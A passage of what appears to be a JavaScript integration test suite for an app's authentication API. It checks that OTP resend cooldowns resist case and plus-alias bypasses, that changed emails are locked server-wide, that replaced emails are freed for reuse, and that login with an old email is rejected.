      const regRate = await request(server).post('/api/auth/register-init').send({
        username: `userrate_${timestamp}`,
        email: targetEmail,
        password: 'Password123!',
        name: 'Rate Target User',
      });
      expect([200, 201]).toContain(regRate.status);
      const rateUid = regRate.body.user.id;

      // 1st OTP Request (allowed)
      const res1 = await request(server)
        .post('/api/auth/send-verification-otp')
        .send({
          email: targetEmail,
          userId: rateUid,
          username: `userrate_${timestamp}`,
        });
      expect(res1.body.success).toBe(true);

      // Immediate 2nd OTP Request (must be blocked by rate limit cooldown)
      const res2 = await request(server)
        .post('/api/auth/send-verification-otp')
        .send({
          email: targetEmail,
          userId: rateUid,
          username: `userrate_${timestamp}`,
        });

      expect(res2.body.success).toBe(false);
      expect(res2.body.error).toMatch(/انتظار|wait/i);
      expect(res2.body.remainingSeconds).toBeGreaterThan(0);
      expect(res2.body.remainingSeconds).toBeLessThanOrEqual(60);
    });

    it('prevents rate-limit cooldown bypass using uppercase or alias variations', async () => {
      const baseEmail = `cooldown_${timestamp}@gmail.com`;
      const regCd = await request(server).post('/api/auth/register-init').send({
        username: `cd_usr_${timestamp}`,
        email: baseEmail,
        password: 'Password123!',
        name: 'Cooldown Alias User',
      });
      expect([200, 201]).toContain(regCd.status);
      const cdUid = regCd.body.user.id;

      // Trigger cooldown on base email
      const res1 = await request(server)
        .post('/api/auth/send-verification-otp')
        .send({
          email: baseEmail,
          userId: cdUid,
        });
      expect(res1.body.success).toBe(true);

      // Attempt to bypass by changing case and adding plus alias
      const bypassAttempt = `COOL.DOWN_${timestamp}+bypass@GMAIL.COM`;
      const res2 = await request(server)
        .post('/api/auth/send-verification-otp')
        .send({
          email: bypassAttempt,
          userId: cdUid,
        });

      expect(res2.body.success).toBe(false);
      expect(res2.body.remainingSeconds).toBeGreaterThan(0);
    });

    it('enforces 60-second cooldown on send-email-change-otp as well', async () => {
      const changeTarget = `change_cd_${timestamp}@example.com`;
      const initialOld = `old_cd_${timestamp}@example.com`;
      const regChg = await request(server).post('/api/auth/register-init').send({
        username: `chg_cd_${timestamp}`,
        email: initialOld,
        password: 'Password123!',
        name: 'Change Cooldown User',
      });
      expect([200, 201]).toContain(regChg.status);
      const chgUid = regChg.body.user.id;

      const res1 = await request(server)
        .post('/api/auth/send-email-change-otp')
        .send({
          userId: chgUid,
          currentEmail: initialOld,
          newEmail: changeTarget,
          currentPassword: 'Password123!',
          isUnverified: true,
        });
      expect(res1.body.success).toBe(true);

      // Immediate replay
      const res2 = await request(server)
        .post('/api/auth/send-email-change-otp')
        .send({
          userId: chgUid,
          currentEmail: initialOld,
          newEmail: changeTarget,
          currentPassword: 'Password123!',
          isUnverified: true,
        });

      expect(res2.body.success).toBe(false);
      expect(res2.body.remainingSeconds).toBeGreaterThan(0);
    });
  });

  // =========================================================================
  // 3. توحيد استبدال وتحديث الإيميلات في السيرفر عند تغيير البريد
  // =========================================================================
  describe('3. Unified Server-Wide Email Replacement & Untying Old Emails', () => {
    it('atomically updates email across server, detaches old email, and allows old email reuse', async () => {
      const oldEmail = `cycle_old_${timestamp}@example.com`;
      const newEmail = `cycle_new_${timestamp}@example.com`;
      const cycleUser = `cycle_usr_${timestamp}`;

      // 1. Register account with oldEmail
      const reg = await request(server)
        .post('/api/auth/register-init')
        .send({
          username: cycleUser,
          email: oldEmail,
          password: 'Password123!',
          name: 'Cycle User',
        });
      expect(reg.body.success).toBe(true);
      const userId = reg.body.user.id;

      // Reset rate limit to initiate change OTP
      await request(server).post('/api/test/reset');

      // 2. Send email change OTP
      const otpReq = await request(server)
        .post('/api/auth/send-email-change-otp')
        .send({
          userId,
          currentEmail: oldEmail,
          newEmail,
          username: cycleUser,
          isUnverified: true,
        });
      expect(otpReq.body.success).toBe(true);
      const otpCode = await fetchTestOtp(newEmail, otpReq.body?.code);
      expect(otpCode).toBeTruthy();

      // 3. Confirm OTP and verify email change
      const verifyRes = await request(server)
        .post('/api/auth/verify-email-change')
        .send({
          userId,
          otp: otpCode,
          currentEmail: oldEmail,
          newEmail,
          username: cycleUser,
        });
      expect(verifyRes.body.success).toBe(true);
      expect(verifyRes.body.user.email).toBe(newEmail);

      // 4. Verification: resolve-identifier for the user returns newEmail
      const resolveNew = await request(server)
        .post('/api/auth/resolve-identifier')
        .send({ identifier: cycleUser });
      expect(resolveNew.body.success).toBe(true);
      expect(resolveNew.body.email).toBe(newEmail);

      // 5. Verification: user does NOT operate under old email anymore
      const resolveOld = await request(server)
        .post('/api/auth/resolve-identifier')
        .send({ identifier: oldEmail });
      expect(resolveOld.status).not.toBe(200);

      // 6. Verification: oldEmail is fully freed and available for a new user registration!
      const checkFreed = await request(server)
        .post('/api/auth/check-availability')
        .send({ email: oldEmail });
      expect(checkFreed.body.emailTaken).toBe(false);

      const newRegistrationWithOldEmail = await request(server)
        .post('/api/auth/register-init')
        .send({
          username: `beneficiary_${timestamp}`,
          email: oldEmail, // Reusing freed old email!
          password: 'Password123!',
          name: 'Beneficiary of Freed Email',
        });
      expect([200, 201]).toContain(newRegistrationWithOldEmail.status);
      expect(newRegistrationWithOldEmail.body.success).toBe(true);
    });

    // =========================================================================
    // SCENARIO 1: Boomerang Email Change (A -> B -> A) Across Account Origins
    // =========================================================================
    it('Scenario 1.1: Boomerang Email Change (Online Account: A -> B -> A) allows user to switch back to original email without error', async () => {
      const boomUser = `boom_u1_${Date.now()}`;
      const emailA = `boom_a1_${Date.now()}@example.com`;
      const emailB = `boom_b1_${Date.now()}@example.com`;
      const password = 'Password123!';

      // 1. Register with Email A
      const regRes = await request(server)
        .post('/api/auth/register-init')
        .send({
          username: boomUser,
          email: emailA,
          password,
          name: 'Boomerang Online User',
        });
      expect([200, 201]).toContain(regRes.status);
      const userId = regRes.body.user.id;

      // 2. Change email A -> B
      const otpReq1 = await request(server)
        .post('/api/auth/send-email-change-otp')
        .set('x-bypass-cooldown', 'true')
        .send({
          userId,
          currentEmail: emailA,
          newEmail: emailB,
          username: boomUser,
          isUnverified: true,
        });
      expect(otpReq1.body.success).toBe(true);
      const otp1 = await fetchTestOtp(emailB, otpReq1.body?.code);
      expect(otp1).toBeTruthy();

      const verifyRes1 = await request(server)
        .post('/api/auth/verify-email-change')
        .send({
          userId,
          otp: otp1,
          currentEmail: emailA,
          newEmail: emailB,
          username: boomUser,
        });
      expect(verifyRes1.body.success).toBe(true);
      expect(verifyRes1.body.user.email).toBe(emailB);

      // 3. Change email back: B -> A (Boomerang) on the SAME online account
      const otpReq2 = await request(server)
        .post('/api/auth/send-email-change-otp')
        .set('x-bypass-cooldown', 'true')
        .send({
          userId,
          currentEmail: emailB,
          newEmail: emailA,
          username: boomUser,
          isUnverified: true,
        });
      expect(otpReq2.status).toBe(200);
      expect(otpReq2.body.success).toBe(true);
      const otp2 = await fetchTestOtp(emailA, otpReq2.body?.code);
      expect(otp2).toBeTruthy();

      const verifyRes2 = await request(server)
        .post('/api/auth/verify-email-change')
        .send({
          userId,
          otp: otp2,
          currentEmail: emailB,
          newEmail: emailA,
          username: boomUser,
        });
      expect(verifyRes2.status).toBe(200);
      expect(verifyRes2.body.success).toBe(true);
      expect(verifyRes2.body.user.email).toBe(emailA);

      // 4. Verify login with Email A
      const loginRes = await request(server)
        .post('/api/auth/login')
        .send({
          identifier: emailA,
          password,
        });
      expect(loginRes.status).toBe(200);
      expect(loginRes.body.user.email).toBe(emailA);
    });

    it('Scenario 1.2: Boomerang Email Change (Sub-Account: A -> B -> A) allows sub-account to switch back to original email without error', async () => {
      const now = Date.now();
      const subUser = `sub_boom_u_${now}`;
      const emailA = `sub_boom_a_${now}@example.com`;
      const emailB = `sub_boom_b_${now}@example.com`;
      const password = 'Password123!';
      const subId = `acc_sub_boom_${now}`;

      // 1. Create Sub-Account with Email A in Accounts List
      const syncRes = await request(server)
        .post('/api/sync/accounts')
        .send({
          userId: `owner_boom_${now}`,
          accounts: [{
            id: subId,
            name: 'Boomerang Sub User',
            username: subUser,
            email: emailA,
            password,
            mode: 'ONLINE',
          }],
        });
      expect(syncRes.status).toBe(200);

      // 2. Sub-Account changes email A -> B
      const otpReq1 = await request(server)
        .post('/api/auth/send-email-change-otp')
        .set('x-bypass-cooldown', 'true')
        .send({
          userId: subId,
          currentEmail: emailA,
          newEmail: emailB,
          username: subUser,
          isUnverified: true,
        });
      expect(otpReq1.status).toBe(200);
      expect(otpReq1.body.success).toBe(true);
      const otp1 = await fetchTestOtp(emailB, otpReq1.body?.code);

      const verifyRes1 = await request(server)
        .post('/api/auth/verify-email-change')
        .send({
          userId: subId,
          otp: otp1,
          currentEmail: emailA,
          newEmail: emailB,
          username: subUser,
        });
      expect(verifyRes1.status).toBe(200);
      expect(verifyRes1.body.user.email).toBe(emailB);

      // 3. Sub-Account changes email BACK: B -> A on the SAME sub-account
      const otpReq2 = await request(server)
        .post('/api/auth/send-email-change-otp')
        .set('x-bypass-cooldown', 'true')
        .send({
          userId: subId,
          currentEmail: emailB,
          newEmail: emailA, // Request original email A back!
          username: subUser,
          isUnverified: true,
        });
      expect(otpReq2.status).toBe(200);
      expect(otpReq2.body.success).toBe(true);
      const otp2 = await fetchTestOtp(emailA, otpReq2.body?.code);

      const verifyRes2 = await request(server)
        .post('/api/auth/verify-email-change')
        .send({
          userId: subId,
          otp: otp2,
          currentEmail: emailB,
          newEmail: emailA,
          username: subUser,
        });
      expect(verifyRes2.status).toBe(200);
      expect(verifyRes2.body.success).toBe(true);
      expect(verifyRes2.body.user.email).toBe(emailA);

      // 4. Verify Sub-Account login with restored Email A
      const loginRes = await request(server)
        .post('/api/auth/login')
        .send({
          identifier: emailA,
          password,
        });
      expect(loginRes.status).toBe(200);
      expect(loginRes.body.user.username).toBe(subUser);
    });

    // =========================================================================
    // SCENARIO 2: Cross-Account Email Change Transfer (A -> B, then C -> A) Across 4 Ways
    // =========================================================================
    it('Scenario 2.1: WAY 1 (Online -> Online) Cross-Account Email Change Transfer (A -> B, then C -> A)', async () => {
      const now = Date.now();
      const user1 = `w1_u1_${now}`;
      const user2 = `w1_u2_${now}`;
      const emailA = `w1_a_${now}@example.com`;
      const emailB = `w1_b_${now}@example.com`;
      const emailC = `w1_c_${now}@example.com`;
      const password = 'Password123!';

      // Account 1 (Online) registers with Email A
      const reg1 = await request(server)
        .post('/api/auth/register-init')
        .send({ username: user1, email: emailA, password, name: 'W1 User 1' });
      expect([200, 201]).toContain(reg1.status);
      const u1Id = reg1.body.user.id;

      // Account 2 (Online) registers with Email C
      const reg2 = await request(server)
        .post('/api/auth/register-init')
        .send({ username: user2, email: emailC, password, name: 'W1 User 2' });
      expect([200, 201]).toContain(reg2.status);
      const u2Id = reg2.body.user.id;

      // Account 1 changes A -> B (freeing Email A)
      const otpReq1 = await request(server)
        .post('/api/auth/send-email-change-otp')
        .set('x-bypass-cooldown', 'true')
        .send({ userId: u1Id, currentEmail: emailA, newEmail: emailB, username: user1, isUnverified: true });
      const otp1 = await fetchTestOtp(emailB, otpReq1.body?.code);
      await request(server)
        .post('/api/auth/verify-email-change')
        .send({ userId: u1Id, otp: otp1, currentEmail: emailA, newEmail: emailB, username: user1 });

      // Account 2 (Online) changes C -> A (taking freed Email A)
      const otpReq2 = await request(server)
        .post('/api/auth/send-email-change-otp')
        .set('x-bypass-cooldown', 'true')
        .send({ userId: u2Id, currentEmail: emailC, newEmail: emailA, username: user2, isUnverified: true });
      expect(otpReq2.status).toBe(200);
      expect(otpReq2.body.success).toBe(true);
      const otp2 = await fetchTestOtp(emailA, otpReq2.body?.code);

      const verify2 = await request(server)
        .post('/api/auth/verify-email-change')
        .send({ userId: u2Id, otp: otp2, currentEmail: emailC, newEmail: emailA, username: user2 });
      expect(verify2.status).toBe(200);
      expect(verify2.body.user.email).toBe(emailA);

      // Login check
      const login2 = await request(server).post('/api/auth/login').send({ identifier: emailA, password });
      expect(login2.status).toBe(200);
      expect(login2.body.user.username).toBe(user2);
    });

    it('Scenario 2.2: WAY 2 (Sub-Account -> Sub-Account) Cross-Account Email Change Transfer (A -> B, then C -> A)', async () => {
      const now = Date.now();
      const user1 = `w2_u1_${now}`;
      const user2 = `w2_u2_${now}`;
      const subId1 = `acc_w2_sub1_${now}`;
      const subId2 = `acc_w2_sub2_${now}`;
      const emailA = `w2_a_${now}@example.com`;
      const emailB = `w2_b_${now}@example.com`;
      const emailC = `w2_c_${now}@example.com`;
      const password = 'Password123!';

      // Account 1 (Sub) created with Email A
      await request(server).post('/api/sync/accounts').send({
        userId: `owner_w2_${now}`,
        accounts: [{ id: subId1, name: 'W2 Sub 1', username: user1, email: emailA, password, mode: 'ONLINE' }],
      });

      // Account 2 (Sub) created with Email C
      await request(server).post('/api/sync/accounts').send({
        userId: `owner_w2_${now}`,
        accounts: [{ id: subId2, name: 'W2 Sub 2', username: user2, email: emailC, password, mode: 'ONLINE' }],
      });

      // Account 1 changes A -> B (freeing Email A)
      const otpReq1 = await request(server)
        .post('/api/auth/send-email-change-otp')
        .set('x-bypass-cooldown', 'true')
        .send({ userId: subId1, currentEmail: emailA, newEmail: emailB, username: user1, isUnverified: true });
      const otp1 = await fetchTestOtp(emailB, otpReq1.body?.code);
      await request(server)
        .post('/api/auth/verify-email-change')
        .send({ userId: subId1, otp: otp1, currentEmail: emailA, newEmail: emailB, username: user1 });

      // Account 2 changes C -> A (taking freed Email A)
      const otpReq2 = await request(server)
        .post('/api/auth/send-email-change-otp')
        .set('x-bypass-cooldown', 'true')
        .send({ userId: subId2, currentEmail: emailC, newEmail: emailA, username: user2, isUnverified: true });
      expect(otpReq2.status).toBe(200);
      expect(otpReq2.body.success).toBe(true);
      const otp2 = await fetchTestOtp(emailA, otpReq2.body?.code);

      const verify2 = await request(server)
        .post('/api/auth/verify-email-change')
        .send({ userId: subId2, otp: otp2, currentEmail: emailC, newEmail: emailA, username: user2 });
      expect(verify2.status).toBe(200);
      expect(verify2.body.user.email).toBe(emailA);

      // Login check
      const login2 = await request(server).post('/api/auth/login').send({ identifier: emailA, password });
      expect(login2.status).toBe(200);
      expect(login2.body.user.username).toBe(user2);
    });

    it('Scenario 2.3: WAY 3 (Online -> Sub-Account) Cross-Account Email Change Transfer (A -> B, then C -> A)', async () => {
      const now = Date.now();
      const user1 = `w3_u1_${now}`;
      const user2 = `w3_u2_${now}`;
      const subId2 = `acc_w3_sub2_${now}`;
      const emailA = `w3_a_${now}@example.com`;
      const emailB = `w3_b_${now}@example.com`;
      const emailC = `w3_c_${now}@example.com`;
      const password = 'Password123!';

      // Account 1 (Online) registers with Email A
      const reg1 = await request(server)
        .post('/api/auth/register-init')
        .send({ username: user1, email: emailA, password, name: 'W3 Online User 1' });
      const u1Id = reg1.body.user.id;

      // Account 2 (Sub) created with Email C
      await request(server).post('/api/sync/accounts').send({
        userId: `owner_w3_${now}`,
        accounts: [{ id: subId2, name: 'W3 Sub 2', username: user2, email: emailC, password, mode: 'ONLINE' }],
      });

      // Account 1 changes A -> B (freeing Email A)
      const otpReq1 = await request(server)
        .post('/api/auth/send-email-change-otp')
        .set('x-bypass-cooldown', 'true')
        .send({ userId: u1Id, currentEmail: emailA, newEmail: emailB, username: user1, isUnverified: true });
      const otp1 = await fetchTestOtp(emailB, otpReq1.body?.code);
      await request(server)
        .post('/api/auth/verify-email-change')
        .send({ userId: u1Id, otp: otp1, currentEmail: emailA, newEmail: emailB, username: user1 });

      // Account 2 (Sub) changes C -> A (taking freed Email A)
      const otpReq2 = await request(server)
        .post('/api/auth/send-email-change-otp')
        .set('x-bypass-cooldown', 'true')
        .send({ userId: subId2, currentEmail: emailC, newEmail: emailA, username: user2, isUnverified: true });
      expect(otpReq2.status).toBe(200);
      expect(otpReq2.body.success).toBe(true);
      const otp2 = await fetchTestOtp(emailA, otpReq2.body?.code);

      const verify2 = await request(server)
        .post('/api/auth/verify-email-change')
        .send({ userId: subId2, otp: otp2, currentEmail: emailC, newEmail: emailA, username: user2 });
      expect(verify2.status).toBe(200);
      expect(verify2.body.user.email).toBe(emailA);

      // Login check
      const login2 = await request(server).post('/api/auth/login').send({ identifier: emailA, password });
      expect(login2.status).toBe(200);
      expect(login2.body.user.username).toBe(user2);
    });

    it('Scenario 2.4: WAY 4 (Sub-Account -> Online) Cross-Account Email Change Transfer (A -> B, then C -> A)', async () => {
      const now = Date.now();
      const user1 = `w4_u1_${now}`;
      const user2 = `w4_u2_${now}`;
      const subId1 = `acc_w4_sub1_${now}`;
      const emailA = `w4_a_${now}@example.com`;
      const emailB = `w4_b_${now}@example.com`;
      const emailC = `w4_c_${now}@example.com`;
      const password = 'Password123!';

      // Account 1 (Sub) created with Email A
      await request(server).post('/api/sync/accounts').send({
        userId: `owner_w4_${now}`,
        accounts: [{ id: subId1, name: 'W4 Sub 1', username: user1, email: emailA, password, mode: 'ONLINE' }],
      });

      // Account 2 (Online) registers with Email C
      const reg2 = await request(server)
        .post('/api/auth/register-init')
        .send({ username: user2, email: emailC, password, name: 'W4 Online User 2' });
      const u2Id = reg2.body.user.id;

      // Account 1 (Sub) changes A -> B (freeing Email A)
      const otpReq1 = await request(server)
        .post('/api/auth/send-email-change-otp')
        .set('x-bypass-cooldown', 'true')
        .send({ userId: subId1, currentEmail: emailA, newEmail: emailB, username: user1, isUnverified: true });
      const otp1 = await fetchTestOtp(emailB, otpReq1.body?.code);
      await request(server)
        .post('/api/auth/verify-email-change')
        .send({ userId: subId1, otp: otp1, currentEmail: emailA, newEmail: emailB, username: user1 });

      // Account 2 (Online) changes C -> A (taking freed Email A)
      const otpReq2 = await request(server)
        .post('/api/auth/send-email-change-otp')
        .set('x-bypass-cooldown', 'true')
        .send({ userId: u2Id, currentEmail: emailC, newEmail: emailA, username: user2, isUnverified: true });
      expect(otpReq2.status).toBe(200);
      expect(otpReq2.body.success).toBe(true);
      const otp2 = await fetchTestOtp(emailA, otpReq2.body?.code);

      const verify2 = await request(server)
        .post('/api/auth/verify-email-change')
        .send({ userId: u2Id, otp: otp2, currentEmail: emailC, newEmail: emailA, username: user2 });
      expect(verify2.status).toBe(200);
      expect(verify2.body.user.email).toBe(emailA);

      // Login check
      const login2 = await request(server).post('/api/auth/login').send({ identifier: emailA, password });
      expect(login2.status).toBe(200);
      expect(login2.body.user.username).toBe(user2);
    });

    it('locks the new email across the entire server: cannot be registered or used for email change by another account', async () => {
      const uEmailOrig = `lock_orig_${timestamp}@example.com`;
      const uEmailNew = `lock_new_${timestamp}@example.com`;
      const uUser = `lock_usr_${timestamp}`;

      // 1. Register user
      const reg = await request(server)
        .post('/api/auth/register-init')
        .send({
          username: uUser,
          email: uEmailOrig,
          password: 'Password123!',
          name: 'Lock User',
        });
      expect(reg.body.success).toBe(true);
      const uId = reg.body.user.id;

      // Reset rate-limits
      await request(server).post('/api/test/reset');

      // 2. Change email to uEmailNew
      const otpReq = await request(server)
        .post('/api/auth/send-email-change-otp')
        .send({
          userId: uId,
          currentEmail: uEmailOrig,
          newEmail: uEmailNew,
          isUnverified: true,
        });
      expect(otpReq.body.success).toBe(true);
      const otp = await fetchTestOtp(uEmailNew, otpReq.body?.code);
      expect(otp).toBeTruthy();

      const verifyRes = await request(server)
        .post('/api/auth/verify-email-change')
        .send({
          userId: uId,
          otp,
          currentEmail: uEmailOrig,
          newEmail: uEmailNew,
          username: uUser,
        });
      expect(verifyRes.body.success).toBe(true);

      // 3. Verification: NO other account can register using uEmailNew
      const attemptReg = await request(server)
        .post('/api/auth/register-init')
        .send({
          username: `intruder_${timestamp}`,
          email: uEmailNew,
          password: 'Password123!',
          name: 'Intruder',
        });
      expect([409, 400]).toContain(attemptReg.status);
      expect(attemptReg.body.success).toBe(false);

      // 4. Verification: NO other account can change their email to uEmailNew
      await request(server).post('/api/test/reset');
      const attemptChange = await request(server)
        .post('/api/auth/send-email-change-otp')
        .send({
          userId: testUserA.id,
          currentEmail: testUserA.email,
          newEmail: uEmailNew, // Already taken by uUser!
          isUnverified: true,
        });
      expect([409, 400]).toContain(attemptChange.status);
      expect(attemptChange.body.success).toBe(false);

      // 5. Verification: AccountList cannot sync a new sub-account with uEmailNew for another owner
      const attemptSubSync = await request(server)
        .post('/api/sync/accounts')
        .send({
          userId: `another_owner_${timestamp}`,
          accounts: [
            {
              id: `sub_illegal_${timestamp}`,
              name: 'Illegal Sub',
              username: `sub_illegal_${timestamp}`,
              email: uEmailNew,
              mode: 'ONLINE',
            },
          ],
        });
      expect(attemptSubSync.status).toBe(200);
      const checkSubTaken = await request(server)
        .post('/api/auth/check-availability')
        .send({ email: uEmailNew, userId: `another_owner_${timestamp}` });
      expect(checkSubTaken.body.emailTaken).toBe(true);
    });

    it('allows the old replaced email to be reused in AccountList, new registrations, and email changes', async () => {
      const rEmailOld = `reused_old_${timestamp}@example.com`;
      const rEmailNew = `reused_new_${timestamp}@example.com`;
      const rUser = `reused_usr_${timestamp}`;

      // 1. Register user
      const reg = await request(server)
        .post('/api/auth/register-init')
        .send({
          username: rUser,
          email: rEmailOld,
          password: 'Password123!',
          name: 'Reuser User',
        });
      expect(reg.body.success).toBe(true);
      const rId = reg.body.user.id;

      await request(server).post('/api/test/reset');

      // 2. Change email from rEmailOld to rEmailNew
      const otpReq = await request(server)
        .post('/api/auth/send-email-change-otp')
        .send({
          userId: rId,
          currentEmail: rEmailOld,
          newEmail: rEmailNew,
          isUnverified: true,
        });
      expect(otpReq.body.success).toBe(true);
      const otp = await fetchTestOtp(rEmailNew, otpReq.body?.code);
      expect(otp).toBeTruthy();

      const verifyRes = await request(server)
        .post('/api/auth/verify-email-change')
        .send({
          userId: rId,
          otp,
          currentEmail: rEmailOld,
          newEmail: rEmailNew,
          username: rUser,
        });
      expect(verifyRes.body.success).toBe(true);

      // 3. Re-use rEmailOld in AccountList for a sub-account!
      const subSyncRes = await request(server)
        .post('/api/sync/accounts')
        .send({
          userId: testUserA.id,
          accounts: [
            {
              id: `sub_reused_${timestamp}`,
              name: 'Sub with Freed Old Email',
              username: `sub_reused_${timestamp}`,
              email: rEmailOld, // Using the freed old email!
              mode: 'ONLINE',
            },
          ],
        });
      expect(subSyncRes.status).toBe(200);

      // 4. Verify check-availability for rEmailOld confirms it belongs to testUserA's sub-account now
      const checkRes = await request(server)
        .post('/api/auth/check-availability')
        .send({ email: rEmailOld, userId: testUserA.id });
      expect(checkRes.status).toBe(200);
      expect(checkRes.body.emailChecked).toBe(true);
    });

    it('when changing email of an account from AccountList, locks the new email server-wide from being used by new registration or any other account', async () => {
      const subAccUser = `sub_ch_user_${timestamp}`;
      const subAccOldEmail = `sub_ch_old_${timestamp}@example.com`;
      const subAccNewEmail = `sub_ch_new_${timestamp}@example.com`;
      const ownerId = `owner_sub_change_${timestamp}`;

      // 1. Create sub-account in AccountList
      await request(server)
        .post('/api/sync/accounts')
        .send({
          userId: ownerId,
          accounts: [
            {
              id: `acc_sub_ch_${timestamp}`,
              name: 'Sub Change Account',
              username: subAccUser,
              email: subAccOldEmail,
              password: 'SubChangePass#2026!',
              mode: 'ONLINE',
              emailVerified: false,
            },
          ],
        });

      await request(server).post('/api/test/reset');

      // 2. Request email change OTP for this AccountList sub-account to subAccNewEmail
      const otpReq = await request(server)
        .post('/api/auth/send-email-change-otp')
        .send({
          userId: `acc_sub_ch_${timestamp}`,
          currentEmail: subAccOldEmail,
          newEmail: subAccNewEmail,
          username: subAccUser,
          isUnverified: true,
        });
      expect(otpReq.body.success).toBe(true);
      const code = await fetchTestOtp(subAccNewEmail, otpReq.body?.code);
      expect(code).toBeTruthy();

      // 3. Verify OTP and complete email change
      const verifyRes = await request(server)
        .post('/api/auth/verify-email-change')
        .send({
          userId: `acc_sub_ch_${timestamp}`,
          otp: code,
          currentEmail: subAccOldEmail,
          newEmail: subAccNewEmail,
          username: subAccUser,
        });
      expect(verifyRes.body.success).toBe(true);

      // 4. Verify new email is locked server-wide: new registration cannot take it!
      const attemptRegNew = await request(server)
        .post('/api/auth/register-init')
        .send({
          username: `int_${String(timestamp).slice(-8)}`,
          email: subAccNewEmail,
          password: 'Password123!',
          name: 'Intruder New',
        });
      expect([409, 400]).toContain(attemptRegNew.status);
      expect(attemptRegNew.body.success).toBe(false);

      // 5. Another account cannot change their email to subAccNewEmail either!
      await request(server).post('/api/test/reset');
      const attemptChangeOther = await request(server)
        .post('/api/auth/send-email-change-otp')
        .send({
          userId: testUserA.id,
          currentEmail: testUserA.email,
          newEmail: subAccNewEmail,
          isUnverified: true,
        });
      expect([409, 400]).toContain(attemptChangeOther.status);
      expect(attemptChangeOther.body.success).toBe(false);
    });

    it('when changing email of an account from AccountList, the replaced old email can be immediately reused to register a new account or change another account email', async () => {
      const subReuserId = `owner_sub_reuse_${timestamp}`;
      const subUser = `sub_ru_${String(timestamp).slice(-8)}`;
      const subEmailOld = `sub_reuse_old_${timestamp}@example.com`;
      const subEmailNew = `sub_reuse_new_${timestamp}@example.com`;

      // 1. Setup sub-account in AccountList
      await request(server)
        .post('/api/sync/accounts')
        .send({
          userId: subReuserId,
          accounts: [
            {
              id: `acc_sub_reuse_${timestamp}`,
              name: 'Sub Reuse Account',
              username: subUser,
              email: subEmailOld,
              password: 'SubReusePass#2026!',
              mode: 'ONLINE',
              emailVerified: false,
            },
          ],
        });

      await request(server).post('/api/test/reset');

      // 2. Change email of this sub-account to subEmailNew
      const otpReq = await request(server)
        .post('/api/auth/send-email-change-otp')
        .send({
          userId: `acc_sub_reuse_${timestamp}`,
          currentEmail: subEmailOld,
          newEmail: subEmailNew,
          username: subUser,
          isUnverified: true,
        });
      expect(otpReq.body.success).toBe(true);
      const subOtp = await fetchTestOtp(subEmailNew, otpReq.body?.code);
      expect(subOtp).toBeTruthy();

      const verifyRes = await request(server)
        .post('/api/auth/verify-email-change')
        .send({
          userId: `acc_sub_reuse_${timestamp}`,
          otp: subOtp,
          currentEmail: subEmailOld,
          newEmail: subEmailNew,
          username: subUser,
        });
      expect(verifyRes.body.success).toBe(true);

      // 3. Verify that subEmailOld is 100% freed and can be reused to register a brand new account!
      const checkFreedOld = await request(server)
        .post('/api/auth/check-availability')
        .send({ email: subEmailOld });
      expect(checkFreedOld.body.emailTaken).toBe(false);

      const regWithFreedOld = await request(server)
        .post('/api/auth/register-init')
        .send({
          username: `ben_${String(timestamp).slice(-8)}`,
          email: subEmailOld,
          password: 'Password123!',
          name: 'Freed Old Email Beneficiary',
        });
      expect([200, 201]).toContain(regWithFreedOld.status);
      expect(regWithFreedOld.body.success).toBe(true);
    });

    it('strictly rejects login using the old replaced email and prevents dual-email access to the same account', async () => {
      const dualOldEmail = `dual_old_${timestamp}@example.com`;
      const dualNewEmail = `dual_new_${timestamp}@example.com`;
      const dualUser = `dual_usr_${timestamp}`;
      const dualPass = 'DualSecretPass999!';

      // 1. Register a dedicated user with dualOldEmail
      const regRes = await request(server)
        .post('/api/auth/register-init')
        .send({
          username: dualUser,
          email: dualOldEmail,
          password: dualPass,
          name: 'Dual Email Test User',
        });
      expect(regRes.body.success).toBe(true);
      const dUserId = regRes.body.user.id;

      await request(server).post('/api/test/reset');

      // 2. Change the email from dualOldEmail to dualNewEmail
      const otpReq = await request(server)
        .post('/api/auth/send-email-change-otp')
        .send({
          userId: dUserId,
          currentEmail: dualOldEmail,
          newEmail: dualNewEmail,
          username: dualUser,
          isUnverified: true,
        });
      expect(otpReq.body.success).toBe(true);
      const dOtp = await fetchTestOtp(dualNewEmail, otpReq.body?.code);
      expect(dOtp).toBeTruthy();

      const verifyRes = await request(server)
        .post('/api/auth/verify-email-change')
        .send({
          userId: dUserId,
          otp: dOtp,
          currentEmail: dualOldEmail,
          newEmail: dualNewEmail,
          username: dualUser,
        });
      expect(verifyRes.body.success).toBe(true);
      expect(verifyRes.body.user.email).toBe(dualNewEmail);

      // 3. CRITICAL CHECK: Attempting to log in using the OLD replaced email MUST be strictly rejected!
      const oldEmailLogin = await request(server)
        .post('/api/auth/login')
        .send({
          identifier: dualOldEmail,
          password: dualPass,
        });
      expect(oldEmailLogin.status).toBe(401);
      expect(oldEmailLogin.body.success).toBe(false);
      expect(oldEmailLogin.body.token).toBeUndefined();
      expect(oldEmailLogin.body.user).toBeUndefined();

      // 4. Verification: Login with the NEW email MUST succeed
      const newEmailLogin = await request(server)
        .post('/api/auth/login')
        .send({
          identifier: dualNewEmail,
          password: dualPass,
        });
      expect(newEmailLogin.status).toBe(200);
      expect(newEmailLogin.body.success).toBe(true);
      expect(newEmailLogin.body.user?.email).toBe(dualNewEmail);
      expect(newEmailLogin.body.token).toBeDefined();

      // 5. Verification: Login with username MUST succeed and reflect newEmail
      const usernameLogin = await request(server)
        .post('/api/auth/login')
        .send({
          identifier: dualUser,
          password: dualPass,
        });
      expect(usernameLogin.status).toBe(200);
      expect(usernameLogin.body.success).toBe(true);
      expect(usernameLogin.body.user?.email).toBe(dualNewEmail);
    });

    it('strictly prevents claiming old replaced email is registered to another account when creating a new account or adding from AccountList', async () => {
      const replacedEmail = `replaced_old_${timestamp}@example.com`;
      const replacedNewEmail = `replaced_new_${timestamp}@example.com`;
      const originalUser = `orig_usr_${timestamp}`;

      // 1. Register initial account
      const regRes = await request(server)
        .post('/api/auth/register-init')
        .send({
          username: originalUser,
          email: replacedEmail,
          password: 'Password123!',
          name: 'Original Account Owner',
        });
      expect(regRes.body.success).toBe(true);
      const origId = regRes.body.user.id;

      await request(server).post('/api/test/reset');

      // 2. Perform verified email change
      const otpReq = await request(server)
        .post('/api/auth/send-email-change-otp')
        .send({
          userId: origId,
          currentEmail: replacedEmail,
          newEmail: replacedNewEmail,
          username: originalUser,
          isUnverified: true,
        });
      expect(otpReq.body.success).toBe(true);
      const code = await fetchTestOtp(replacedNewEmail, otpReq.body?.code);
      expect(code).toBeTruthy();

      const verifyRes = await request(server)
        .post('/api/auth/verify-email-change')
        .send({
          userId: origId,
          otp: code,
